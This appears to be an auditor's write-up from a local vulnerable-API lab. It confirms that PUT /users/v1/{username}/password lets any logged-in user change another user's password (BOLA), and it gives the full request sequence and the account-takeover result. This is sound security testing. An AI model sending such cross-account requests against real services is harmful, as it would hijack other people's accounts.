# H5 Audit — BOLA on PUT /users/v1/{username}/password

**Hypothesis:** PUT /users/v1/{username}/password updates the password for the username in the path without checking that the authenticated caller owns that account (BOLA).

**Auditor method:** Independent two-account reproduction against live gym (`http://localhost:5300`). Did not read verifier evidence.

**Audit status:** `audited-confirmed`

## Setup (throwaway accounts)

| Role     | Username             | Password              |
|----------|----------------------|-----------------------|
| Attacker | `aud_atk_1785708163` | `AtkPass_Audit1!`     |
| Victim   | `aud_vic_1785708163` | `VicPass_Orig1!` (then hijacked to `VicPass_Hijacked99!`) |

Both registered via `POST /users/v1/register` (HTTP 200, status success).

## Reproduction steps and observations

### 1. Attacker authenticates

```http
POST /users/v1/login
{"username":"aud_atk_1785708163","password":"AtkPass_Audit1!"}
```

Response: `status: success`, JWT `auth_token` issued (subject = attacker).

### 2. Baseline — victim owns original password

```http
POST /users/v1/login
{"username":"aud_vic_1785708163","password":"VicPass_Orig1!"}
```

Result: HTTP 200, successful login with original password.

### 3. Cross-account password change (BOLA attempt)

Authenticated as **attacker only**, request password change for **victim**:

```http
PUT /users/v1/aud_vic_1785708163/password
Authorization: Bearer <attacker_token>
Content-Type: application/json

{"password":"VicPass_Hijacked99!"}
```

**Result: HTTP 204** (empty body) — server accepted the change for a different user's account.

### 4. Impact verification

| Check | Request | Result |
|-------|---------|--------|
| New password works for victim | `POST /users/v1/login` with `VicPass_Hijacked99!` | HTTP 200, `status: success`, auth_token issued for victim |
| Old password rejected | `POST /users/v1/login` with `VicPass_Orig1!` | `status: fail`, message: "Password is not correct for the given username." |

Victim account takeover is complete: attacker permanently replaced victim's credential without any ownership/authorization check.

### 5. Control — unauthenticated request rejected

```http
PUT /users/v1/aud_vic_1785708163/password
{"password":"should_fail"}
```

Result: HTTP 401 — `"No authorization token provided"`. Authn is required; **authz (object ownership) is not**.

## Success criterion

Finding is real if a non-admin, non-owner token can change another user's password and that change is durable (login with new secret succeeds). **Met.**

## Verdict

**audited-confirmed.** `PUT /users/v1/{username}/password` binds the update to the path username only. Any valid bearer token (attacker) can set any other user's password. Classic BOLA / broken object-level authorization.
